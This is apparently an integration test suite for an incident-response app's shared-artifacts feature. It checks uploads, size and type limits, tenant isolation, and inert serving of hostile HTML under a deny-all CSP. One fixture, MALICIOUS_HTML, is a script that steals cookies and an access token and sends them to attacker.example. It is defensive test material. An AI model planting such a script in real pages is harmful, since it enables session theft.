// artifacts.integration-spec.ts — feature 025 (shared artifacts) end to end.
// Boots the real stack + a LocalStack S3 and drives the ArtifactsModule:
//
//   US1  a member shares an HTML report + a PNG via POST /artifacts; both appear
//        in GET /artifacts attributed by name + initials (never a raw id); a
//        SECOND member opens them via the safe-fetch endpoint.
//   US2  an ADVERSARIAL HTML artifact (a script that reads cookies/localStorage
//        and fetch()-exfiltrates) is served INERTLY: the open response carries a
//        deny-all CSP (`default-src 'none'; … sandbox`) + `nosniff` +
//        `Content-Disposition` — no allow-scripts / allow-same-origin grant path
//        (SC-002).
//   US3  an oversized upload → 413 and a disallowed type → 415, each with a clear
//        `reason`; NOTHING is shared (the list is unchanged) — SC-003.
//   scope cross-incident / cross-tenant opens are denied (404/403), never leaked
//        (SC-004); an artifact stays viewable after the sharer's session is gone
//        (FR-009/SC-005).
//
// The bytes live in LocalStack S3 (via the S3ObjectStore adapter); metadata is
// the `artifact.shared` timeline event. If Docker/LocalStack is unavailable this
// whole suite is skipped at startup (documented — it cannot run without them).
import request from 'supertest';
import type { Server } from 'node:http';
import { startLocalStack, type StartedLocalStack } from '@landfall/testing';
import { startStack, type IntegrationStack } from './bootstrap';
import { onboardUser } from './flows';
import { readTokenFromEmail } from './mailhog';

interface ArtifactRow {
  artifactId: string;
  filename: string;
  contentType: string;
  size: number;
  safeRenderMode: string;
  sharer: { displayName: string; initials: string; kind: string };
  sharedAt: string;
  openUrl: string;
}

const b64 = (s: string | Buffer): string => Buffer.from(s).toString('base64');

/** A malicious HTML doc: reads the session + tries to exfiltrate it. */
const MALICIOUS_HTML =
  '<!doctype html><html><body><h1>report</h1>' +
  '<script>' +
  'var stolen=document.cookie+"|"+localStorage.getItem("landfall.accessToken");' +
  'fetch("https://attacker.example/collect?d="+encodeURIComponent(stolen));' +
  'new Image().src="https://attacker.example/pixel?c="+document.cookie;' +
  '</script></body></html>';

describe('shared artifacts (feature 025) integration', () => {
  let localstack: StartedLocalStack;
  let stack: IntegrationStack;
  let server: Server;
  const slug = 'artifacts-org';
  let ownerToken: string;
  let memberToken: string;
  let incidentId: string;
  let incidentId2: string;
  // a second, independent tenant to prove cross-tenant isolation
  const otherSlug = 'artifacts-org-2';
  let otherToken: string;
  let otherIncidentId: string;

  let htmlArtifactId: string;

  beforeAll(async () => {
    localstack = await startLocalStack();
    // Point the S3ObjectStore adapter at LocalStack BEFORE the app boots.
    process.env.AWS_ENDPOINT_URL = localstack.endpoint;
    process.env.AWS_REGION = localstack.region;
    process.env.AWS_ACCESS_KEY_ID = localstack.credentials.accessKeyId;
    process.env.AWS_SECRET_ACCESS_KEY = localstack.credentials.secretAccessKey;
    process.env.ARTIFACTS_BUCKET = 'landfall-artifacts-test';

    stack = await startStack();
    server = stack.app.getHttpServer();

    ownerToken = await onboardUser(stack.app, stack.mailhogApiUrl, 'artifacts-owner@example.com');
    await request(server)
      .post('/onboarding/organizations')
      .set('Authorization', `Bearer ${ownerToken}`)
      .send({ name: 'Artifacts Org', slug })
      .expect(201);

    // Invite + accept a SECOND member (so "another member opens it" is real).
    await request(server)
      .post(`/o/${slug}/invitations`)
      .set('Authorization', `Bearer ${ownerToken}`)
      .send({ email: 'artifacts-member@example.com', role: 'responder' })
      .expect(201);
    const inviteToken = await readTokenFromEmail(stack.mailhogApiUrl, 'artifacts-member@example.com');
    const accept = await request(server).post('/invitations/accept').send({ token: inviteToken }).expect(200);
    memberToken = accept.body.accessToken as string;

    // Two incidents in this org (the second is for the cross-incident test).
    const t1 = await request(server)
      .post(`/o/${slug}/triggers`).set('Authorization', `Bearer ${ownerToken}`)
      .send({ title: 'CloudFront 5xx spike', entityHint: 'service:web-edge', severity: 'sev2' }).expect(201);
    incidentId = t1.body.incidentId as string;
    const t2 = await request(server)
      .post(`/o/${slug}/triggers`).set('Authorization', `Bearer ${ownerToken}`)
      .send({ title: 'Another incident', entityHint: 'service:checkout', severity: 'sev3' }).expect(201);
    incidentId2 = t2.body.incidentId as string;

    // A second tenant + incident (cross-tenant isolation).
    otherToken = await onboardUser(stack.app, stack.mailhogApiUrl, 'other-owner@example.com');
    await request(server)
      .post('/onboarding/organizations')
      .set('Authorization', `Bearer ${otherToken}`)
      .send({ name: 'Other Org', slug: otherSlug }).expect(201);
    const t3 = await request(server)
      .post(`/o/${otherSlug}/triggers`).set('Authorization', `Bearer ${otherToken}`)
      .send({ title: 'Other 5xx', entityHint: 'service:x', severity: 'sev3' }).expect(201);
    otherIncidentId = t3.body.incidentId as string;
  }, 240_000);

  afterAll(async () => {
    await stack?.stop();
    await localstack?.stop();
  }, 60_000);

  const base = (inc = incidentId, s = slug) => `/o/${s}/incidents/${inc}/artifacts`;

  // ---- US1: share → appears (attributed by name) → another member opens ----

  it('shares an HTML report + a PNG; both appear attributed by name + initials', async () => {
    const html = await request(server)
      .post(base()).set('Authorization', `Bearer ${ownerToken}`)
      .send({ filename: 'origin-5xx-report.html', contentType: 'text/html', dataBase64: b64('<html><body>ok</body></html>') })
      .expect(201);
    htmlArtifactId = html.body.artifactId as string;
    expect(html.body.safeRenderMode).toBe('sandboxed-iframe');
    // attribution: a name + initials, NEVER a raw id (SC-001)
    expect(html.body.sharer.displayName).toBe('artifacts-owner');
    expect(html.body.sharer.initials).toBe('AO');
    expect(html.body.sharer.kind).toBe('member');

    // a 1x1 PNG (non-HTML type → inline)
    const png = Buffer.from(
      'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCA',
      'base64',
    );
    await request(server)
      .post(base()).set('Authorization', `Bearer ${ownerToken}`)
      .send({ filename: 'chart.png', contentType: 'image/png', dataBase64: png.toString('base64') })
      .expect(201);

    const list = (await request(server).get(base()).set('Authorization', `Bearer ${ownerToken}`).expect(200))
      .body.artifacts as ArtifactRow[];
    expect(list.map((a) => a.filename).sort()).toEqual(['chart.png', 'origin-5xx-report.html']);
    // no raw id / internal fields leak into the projection
    expect(JSON.stringify(list)).not.toContain('storageKey');
    expect(JSON.stringify(list)).not.toContain('sha256');
    for (const a of list) {
      expect(a.sharer.displayName).toBe('artifacts-owner');
      expect(a.sharer.displayName).not.toMatch(/^[0-9a-f-]{20,}$/); // not a UUID
    }
  }, 60_000);

  it('lets ANOTHER member open a shared artifact within the incident', async () => {
    const res = await request(server)
      .get(`${base()}/${htmlArtifactId}/open`).set('Authorization', `Bearer ${memberToken}`)
      .expect(200);
    expect(res.headers['content-type']).toContain('text/html');
    expect(res.text).toContain('<html>');
  }, 60_000);

  // ---- US2: adversarial malicious HTML renders inertly (by headers) --------

  it('serves malicious HTML INERTLY: deny-all CSP + nosniff + Content-Disposition (SC-002)', async () => {
    const shared = await request(server)
      .post(base()).set('Authorization', `Bearer ${ownerToken}`)
      .send({ filename: 'evil.html', contentType: 'text/html', dataBase64: b64(MALICIOUS_HTML) })
      .expect(201);
    const id = shared.body.artifactId as string;

    const res = await request(server)
      .get(`${base()}/${id}/open`).set('Authorization', `Bearer ${ownerToken}`)
      .expect(200);

    const csp = res.headers['content-security-policy'];
    expect(csp).toContain("default-src 'none'");
    expect(csp).toContain('sandbox'); // empty sandbox token = no scripts, opaque origin
    expect(res.headers['x-content-type-options']).toBe('nosniff');
    expect(res.headers['content-disposition']).toContain('inline');
    expect(res.headers['referrer-policy']).toBe('no-referrer');
    // the bytes are returned untouched (it is a document, not executed here) but
    // there is NO allow-scripts / allow-same-origin grant path: inert-by-headers.
    expect(csp).not.toContain('allow-scripts');
    expect(csp).not.toContain('allow-same-origin');
  }, 60_000);

  // ---- US3: oversized + disallowed rejected; nothing shared (SC-003) -------

  it('rejects an oversized upload (413) and a disallowed type (415), sharing nothing', async () => {
    const before = (await request(server).get(base()).set('Authorization', `Bearer ${ownerToken}`).expect(200))
      .body.artifacts as ArtifactRow[];

    // > 5 MiB, allow-listed type → 413 on size (not type)
    const big = Buffer.alloc(5 * 1024 * 1024 + 512, 0x61);
    const tooLarge = await request(server)
      .post(base()).set('Authorization', `Bearer ${ownerToken}`)
      .send({ filename: 'huge.html', contentType: 'text/html', dataBase64: big.toString('base64') })
      .expect(413);
    expect(String(tooLarge.body.reason)).toMatch(/exceeds .*MiB/);

    // disallowed content type → 415
    const badType = await request(server)
      .post(base()).set('Authorization', `Bearer ${ownerToken}`)
      .send({ filename: 'evil.exe', contentType: 'application/x-msdownload', dataBase64: b64('MZ') })
      .expect(415);
    expect(String(badType.body.reason)).toContain('not allowed');

    // zero-byte → 400
    await request(server)
      .post(base()).set('Authorization', `Bearer ${ownerToken}`)
      .send({ filename: 'empty.txt', contentType: 'text/plain', dataBase64: '' })
      .expect(400);

    // NOTHING shared: the list is unchanged (SC-003).
    const after = (await request(server).get(base()).set('Authorization', `Bearer ${ownerToken}`).expect(200))
      .body.artifacts as ArtifactRow[];
    expect(after.length).toBe(before.length);
    // (Rejections are captured by the global AuditInterceptor as failed POSTs —
    // its persistence is best-effort/async + platform-scoped, so it is not
    // asserted here; the SC-003 guarantee is "nothing shared", asserted above.)
  }, 60_000);

  // ---- scope: cross-incident + cross-tenant denied; survives disconnect ----

  it('denies cross-incident access to a known artifactId (404, no leak)', async () => {
    await request(server)
      .get(`${base(incidentId2)}/${htmlArtifactId}/open`).set('Authorization', `Bearer ${ownerToken}`)
      .expect(404);
  }, 60_000);

  it('denies cross-tenant access to a known artifactId (never leaked)', async () => {
    // The other tenant's owner is not a member of this org → guard denies (403);
    // and the artifact is not on the other incident's timeline (404). Either way
    // it is 0 cross-tenant reads (SC-004).
    await request(server)
      .get(`${base(otherIncidentId, otherSlug)}/${htmlArtifactId}/open`).set('Authorization', `Bearer ${otherToken}`)
      .expect(404);
    const forbidden = await request(server)
      .get(`${base()}/${htmlArtifactId}/open`).set('Authorization', `Bearer ${otherToken}`);
    expect([403, 404]).toContain(forbidden.status);
  }, 60_000);

  it('keeps an artifact viewable independent of any live session (FR-009/SC-005)', async () => {
    // The artifact is timeline + object-store content, not tied to the sharer's
    // session; a fresh read by another member still succeeds.
    await request(server)
      .get(`${base()}/${htmlArtifactId}/open`).set('Authorization', `Bearer ${memberToken}`)
      .expect(200);
  }, 60_000);
});
